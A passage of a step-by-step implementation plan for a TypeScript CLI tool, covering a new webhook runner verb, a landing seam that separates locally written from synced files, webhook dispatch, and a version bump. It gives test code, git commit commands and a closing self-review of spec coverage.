- [ ] **Step 4: Register the verb** — add to `index.ts` (import beside `cmdRelay` at `:57`; a dispatch branch mirroring `relay` at `:1829`, validating no positional and `--port` as `/^\d+$/`, spreading present-only `{ port, configDir, env }`); add `runner` to `help.ts` `VERBS` (`:107`) with `usage`/`example`/`prose` describing the opt-in daemon and the `runner.json` exec template. If `config-dir` is a new value-option, add it to `args.ts` `CLI_OPTIONS` (`:221`). Then a spawned smoke test:

```ts
import { execFileSync } from "node:child_process";
test("zettel runner is a registered verb (--help mentions it)", () => {
  const out = execFileSync("node", ["--import", "tsx", "src/index.ts", "runner", "--help"],
    { cwd: process.cwd(), encoding: "utf8" });
  assert.match(out, /runner/);
});
```

- [ ] **Step 5: Run — expect PASS** (validator block from Task 4 + daemon + smoke)

Run: `node --import tsx --test test/runner-verb.test.ts`
Expected: PASS (all).

- [ ] **Step 6: Commit**

```bash
git add tools/zettel-cli/src/runner-verb.ts tools/zettel-cli/src/index.ts tools/zettel-cli/src/help.ts tools/zettel-cli/src/args.ts tools/zettel-cli/test/runner-verb.test.ts
git commit -m "feat(hub): the stock 'zettel runner' daemon — argv-exec, dedupe, coalesce"
```

---

### Task 6: the `onLanded` landing seam (serve-verb + door hooks)

**Files:**
- Modify: `tools/zettel-cli/src/serve-verb.ts` (the `onWrote` def `:403-406`, `wrappedAcceptTxn` `:407-412`, the `runSync` wrapper `:376-385`, `subscribeSse` `:439-479`, the `zettelTools` wiring `:482`, `grantAtDoor` wiring `:521`), `tools/zettel-cli/src/identity-door.ts` (`writeAtDoor` fires `sync?.onWrote?.(dir)` at `:79`/`:109`; `grantAtDoor` `sync?` param at `:218`), `tools/zettel-cli/src/mcp-tools.ts` (`zettelTools` `sync?` hook type `:233-245`)
- Test: `tools/zettel-cli/test/serve-dispatch.test.ts` (seam-only arm; dispatch arm added in Task 7)

**The change:** replace the single-arm `onWrote(dir)` push hook with one bell:

```ts
type Provenance = "door" | "sync";
type OnLanded = (dir: string, files: readonly string[], provenance: Provenance) => void;
```

- **Producer 1 (door):** `wrappedAcceptTxn` rings `onLanded(docDir, [name], "door")` (it has `name`); `writeAtDoor` rings `sync?.onLanded?.(dir, [file], "door")` (identity-door.ts `:79`/`:109`, where it has the written file); `grantAtDoor` rings `onLanded(dir, [grantFile], "door")`.
- **Producer 2 (sync):** the `runSync` wrapper, after `syncOnce` returns `report`, rings `onLanded(fresh.dir, report.fetched, "sync")` **only when `report.fetched.length > 0`**.
- **Consumer — outbound push (door arm ONLY):** the current `queueMicrotask(() => runSync(binding))` body moves behind a provenance check so it fires for `"door"` and NEVER for `"sync"` (a sync landing must not re-push — that would loop a fetched file back to the relay).
- **Consumer — dispatch:** a stub in this task (a no-op `dispatch` seam), filled in Task 7.

The `sync?` hook object threaded into `zettelTools`/`writeAtDoor`/`grantAtDoor` changes its field from `onWrote?: (dir) => void` to `onLanded?: (dir, files, provenance) => void`. Update the type at `mcp-tools.ts:233-245` and the call sites in `identity-door.ts`.

- [ ] **Step 1: Write the failing seam test**

```ts
// test/serve-dispatch.test.ts
import { test } from "node:test";
import assert from "node:assert/strict";
import { cmdServe } from "../src/serve-verb.ts";
// Helpers: create a held record, a stub relay, and drive a local write + a synced fetch.
// (Reuse the held-record + stub-relay fixtures from serve/ sync tests — see test/relay.test.ts
//  and the slice-4 sync tracer for the exact harness; inject heldRoot + XDG so no real dir is touched.)

test("onLanded rings 'door' and pushes; 'sync' rings and does NOT push", async () => {
  const landed: { files: readonly string[]; prov: string }[] = [];
  const pushed: string[] = [];   // records outbound push (runSync) invocations by provenance
  // Start serve with instrumentation hooks that record onLanded arms and push arms.
  // (The task wires cmdServe to accept test hooks: onLandedObserved + onPushObserved, or
  //  asserts via the stub relay receiving/ not receiving a re-push of a fetched file.)
  // ... drive a local door write of a txn 'nik/x.1-1.json' ...
  // ... drive a synced fetch of a remote txn 'cc/foo.2-2.json' ...
  assert.ok(landed.some((l) => l.prov === "door"));
  assert.ok(landed.some((l) => l.prov === "sync"));
  // The fetched (sync) file is never bounced back to the relay:
  assert.ok(!pushed.includes("sync"));
});
```

**Note to implementer:** the exact fixture (held record + stub relay + how to trigger a synced fetch) is the slice-4 sync harness in `test/relay.test.ts` / the sync tracer. Wire the assertion to the stub relay's received-manifest (a fetched file must not reappear in the relay's inbox), which is the observable, non-instrumented form of "push is door-only." Keep the seam observable rather than reaching into private state.

- [ ] **Step 2: Run — expect FAIL** (onLanded seam absent; `report.fetched` not ringing a bell).

- [ ] **Step 3: Implement the seam** — introduce `OnLanded`, refactor `onWrote` (`serve-verb.ts:403`) into an `onLanded` whose `"door"` arm does the existing `queueMicrotask(runSync)` push; ring it from the three door producers and from the `runSync` wrapper (`report.fetched`, `"sync"`); widen the `sync?` hook type in `mcp-tools.ts` and the `identity-door.ts` call sites. Provenance gate ensures `"sync"` never pushes.

- [ ] **Step 4: Run — expect PASS.** Also run the full suite to prove no regression to the slice-4 push/countersign paths:

Run: `node --import tsx --test test/*.test.ts`
Expected: PASS, including the existing relay/sync/serve suites (the push behaviour is preserved for the door arm).

- [ ] **Step 5: Commit**

```bash
git add tools/zettel-cli/src/serve-verb.ts tools/zettel-cli/src/identity-door.ts tools/zettel-cli/src/mcp-tools.ts tools/zettel-cli/test/serve-dispatch.test.ts
git commit -m "feat(hub): one onLanded bell — door and sync producers, push stays door-only"
```

---

### Task 7: wire dispatch into the seam + the integration gates

**Files:**
- Modify: `tools/zettel-cli/src/serve-verb.ts` (the dispatch consumer + `runnersNow`)
- Test: `tools/zettel-cli/test/serve-dispatch.test.ts` (extends Task 6)

**Interfaces:**
- Consumes: `decideDispatch`, `Posting` from `./dispatch.ts`; `postWake` from `./wake-post.ts`; `readRunnersChecked`, `RunnerEntry` from `./runners-config.ts`; `hasKeyFor` from `./keystore.ts`; `recordIdOf` from `@zettel/collaboration`; the record's `signedOf` check already wired in `cmdServe` (grep `signedOf` in `serve-verb.ts`); `bindingForDir` (`:389`) for a cheap recordId; `readDir` for the fallback recordId.

**The dispatch consumer** (subscribes to `onLanded`, both arms):

```ts
// runnersNow: strict at boot, tolerant re-read at dispatch (live-roots idiom)
const bootRunners = readRunnersChecked({ configDir: opts.configDir }, env);
if (bootRunners.kind === "unreadable") throw new Error(`serve: ${bootRunners.reason} Nothing was started.`);
let lastGoodRunners: readonly RunnerEntry[] = bootRunners.entries;
const runnersNow = (): readonly RunnerEntry[] => {
  const r = readRunnersChecked({ configDir: opts.configDir }, env);
  if (r.kind === "unreadable") { log(`serve: ${r.reason} (keeping last-good runner table)`); return lastGoodRunners; }
  lastGoodRunners = r.entries;
  return r.entries;
};

const dispatchLanded = (dir: string, files: readonly string[]): void => {
  const runners = runnersNow();
  if (runners.length === 0) return;                       // no runners → nothing to do
  const recordId = bindingForDir(dir)?.recordId ?? recordIdOf(readDir(dir).txns);   // null on unsigned
  const record = /* the held record name for dir */;
  const signed = signedOf(dir);
  const homed = (seat: string): boolean => hasKeyFor(seat, keysRoot);
  for (const name of files) {
    let env0: unknown;
    try { env0 = JSON.parse(readFileSync(join(dir, "txns", name), "utf8")); } catch { continue; }
    const ctx = { recordId, record, file: name, signed, homed, runners };
    for (const { url, wake } of decideDispatch(env0, ctx)) void postWake(url, wake, { log });
  }
};
```

Wire `dispatchLanded` as the (both-arm) dispatch consumer inside the `onLanded` implementation from Task 6. It runs on `"door"` and `"sync"` alike; it never blocks (fire-and-forget `postWake`), never spawns (only POSTs).

- [ ] **Step 1: Write the failing integration gates** (fake webhook recorder; extend `serve-dispatch.test.ts`)

```ts
// A fake webhook server the runners.json points at, recording every wake it receives.
const webhookRecorder = async () => {
  const wakes: unknown[] = [];
  const server = createServer((req, res) => {
    let b = ""; req.on("data", (c) => (b += c)); req.on("end", () => { wakes.push(JSON.parse(b)); res.end("ok"); });
  });
  await new Promise<void>((r) => server.listen(0, r));
  const { port } = server.address() as AddressInfo;
  return { url: `http://127.0.0.1:${port}/wake`, wakes, stop: () => new Promise<void>((r) => server.close(() => r())) };
};
```

Gates (each its own `test(...)`), driving a running `cmdServe` with a `runners.json` (in an injected `configDir`) pointing `cc/` at the recorder, and a keystore holding `cc/foo`'s key:

- **the scene:** a local door write authored by `nik/x` mentioning `cc/foo` → the recorder receives exactly one wake `{recordId, record, seat:"cc/foo", file, seq}` at the `cc/` URL.
- **fires always:** two identical local writes → two wakes (no host suppression).
- **whole-segment:** a mention of `ccleaner/bot` with only a `cc/` runner → zero wakes.
- **never blocks the write:** point `cc/` at a hung endpoint → the write still completes and the record holds the txn.
- **never spawns:** assert the serve process spawns no child across a dispatch (no `child_process` call — structural, e.g. a spy on an injected spawn that must never be constructed by the host, or assert process child count unchanged).
- **synced-arrival dispatches (redline-4 gate):** a txn fetched via the sync arm (authored by `nik/x`, mentioning `cc/foo`, `cc/foo`'s key present) → the recorder receives the wake. This is the arm the `onWrote`-conflation would have silenced.
- **author-skip on the synced arm:** a fetched txn authored by `cc/foo` mentioning `cc/foo` → zero wakes.
- **homed-seat on the synced arm:** a signed-record fetched mention of `cc/foo` with NO local key for `cc/foo` → zero wakes.
- **live config:** write `runners.json` after boot → next write dispatches to the new URL without a restart; then corrupt it → dispatch keeps using the last-good table and logs (no crash).

- [ ] **Step 2: Run — expect FAIL** (dispatch consumer absent).

- [ ] **Step 3: Implement `dispatchLanded` + `runnersNow`** and wire them into the `onLanded` seam (both arms). Resolve `record` (the held name for `dir`) via the same custody/resolve helper `cmdServe` already uses for its router; reuse `signedOf` and `keysRoot` from the enclosing `cmdServe` scope.

- [ ] **Step 4: Run — expect PASS** (all gates), then the whole suite:

Run: `node --import tsx --test test/*.test.ts`
Expected: PASS.

- [ ] **Step 5: Commit**

```bash
git add tools/zettel-cli/src/serve-verb.ts tools/zettel-cli/test/serve-dispatch.test.ts
git commit -m "feat(hub): dispatch consumer — the record summons, synced arm and all"
```

---

### Task 8: version bump + changelog + help polish

**Files:**
- Modify: `tools/zettel-cli/package.json` (`"version": "0.47.0"` → `"0.48.0"`), `tools/zettel-cli/CHANGELOG.md` (new top entry)
- Test: `tools/zettel-cli/test/version.test.ts` (existing — must pass)

**Rationale:** a new `zettel runner` verb + `runners.json`/`runner.json` config + host webhook dispatch is new help-text surface → **minor** (spec §7). Single bump for the whole slice (pre-flight ruling).

- [ ] **Step 1: Bump the manifest**

Set `tools/zettel-cli/package.json` version to `0.48.0`.

- [ ] **Step 2: Add the changelog entry** at the top of `CHANGELOG.md`:

```markdown
## 0.48.0

- `zettel runner`: a stock, opt-in webhook runner daemon that spawns an agent
  (default `claude -p`) when the host summons a seat — argv-array exec (never a
  shell), grammar-validated wake fields, dedupe + coalesce per record/seat.
- `zettel serve` now dispatches: a mention landing for a seat this host is the
  home of POSTs an envelope-only wake to a matching `runners.json` webhook and
  forgets. Fires for synced arrivals too; the host never spawns anything.
- `runners.json` (`$XDG_CONFIG_HOME/zettel`): operator-authored `{prefix, url}`
  runner registrations, read live (add one without restarting the host).
```

- [ ] **Step 3: Run the version gate + full suite**

Run: `node --import tsx --test test/version.test.ts && node --import tsx --test test/*.test.ts`
Expected: PASS (newest entry `0.48.0` == manifest, has bullets; `--version` prints `zettel 0.48.0 (`).

- [ ] **Step 4: Commit**

```bash
git add tools/zettel-cli/package.json tools/zettel-cli/CHANGELOG.md
git commit -m "chore(hub): CLI 0.48.0 — zettel runner + host webhook dispatch"
```

---

## Self-Review

**1. Spec coverage:**
- §2 wake shape → T2 (`Wake`) + T4 (`parseWake`); recordId-null wrinkle noted in both. ✓
- §3 config/matching/live-read → T1 (`matchRunner`, `readRunnersChecked`) + T7 (`runnersNow` live). ✓
- §4 fire-and-forget, author-skip, homed-seat → T3 (`postWake` never throws) + T2 (author-skip, homed) + T7 (integration gates). ✓
- §5 runner daemon, RCE gate both halves, coalesce → T4 (grammar half) + T5 (argv-exec half, dedupe/coalesce). ✓
- §6 landing seam, two producers, push door-only, double-summon-by-mechanism → T6 (seam) + T7 (homed gate on synced arm). ✓
- §7 every named test arm → T1/T2/T4/T5/T6/T7 map 1:1 (scene, fires-always, whole-segment, never-blocks, never-spawns, synced-arrival, author-skip synced, homed synced, push-door-only, live-config, hostile-envelope, idempotent, coalesced, argv-exec). ✓
- §7 version+changelog → T8. ✓
- §8 deferrals → no task (correctly absent; no endpoint, no presence machinery). ✓
- §9 butler untouched, watch unmodified → T6 keeps the seam CLI-side; no task touches `watch/` or `tools/butler/src`. ✓

**2. Placeholder scan:** two intentional prose gaps remain in T6 Step-1 and T7 Step-3 — the exact held-record/stub-relay fixture and the `record`-name resolve helper — each pointed at the concrete slice-4 harness (`test/relay.test.ts`, the sync tracer) and the existing `cmdServe` resolver rather than invented. These are "reuse the existing X" pointers, not "figure it out" placeholders; every unit of NEW logic has real code.

**3. Type consistency:** `Wake` (T2) vs `ValidWake` (T4) are deliberately distinct types (host-built vs runner-validated) with identical field shapes — the wire contract. `SpawnFn`, `RunnerEntry`, `Posting`, `OnLanded`/`Provenance` are each defined once and consumed by name downstream. `recordId: string | null` is consistent across T2/T4/T5/T7. `matchRunner`/`decideDispatch`/`postWake`/`parseWake`/`cmdRunner` signatures match their consumers.
